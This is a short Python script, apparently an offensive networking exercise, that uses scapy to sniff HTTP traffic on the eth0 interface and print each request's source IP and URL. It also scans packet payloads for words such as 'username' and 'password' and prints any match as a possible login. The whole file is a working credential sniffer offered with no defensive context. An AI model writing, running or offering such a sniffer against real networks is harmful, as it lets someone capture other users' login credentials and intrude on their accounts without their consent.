#!/usr/bin/env python3

import scapy.all as scapy
from scapy.layers.http import *

scapy.bind_bottom_up(scapy.TCP, HTTP, dport=8000)
scapy.bind_bottom_up(scapy.TCP, HTTP, sport=8000)

def sniff(interface):
    scapy.sniff(iface=interface, store=False, session=scapy.TCPSession, prn=process_sniffed_packet)

def get_url(packet):
    return packet[HTTPRequest].Host + packet[HTTPRequest].Path

def get_login_info(packet):
    if scapy.Raw in packet:
        load = packet[scapy.Raw].load.lower()
        keywords = (b'username', b'user', b'login', b'password', b'pass')

        if any(keyword in load for keyword in keywords):
            return load.decode('utf-8', errors='replace')

def process_sniffed_packet(packet):
    if HTTPRequest in packet:
        source_ip = packet[scapy.IP].src
        url = get_url(packet)
        print(f'[+] HTTP Request:   `[SRC] {source_ip} -> [DST] {url.decode("utf-8")}`')

        login_info = get_login_info(packet)
        if login_info:
            print(f'[+] Possible login: `{login_info}`')


sniff('eth0')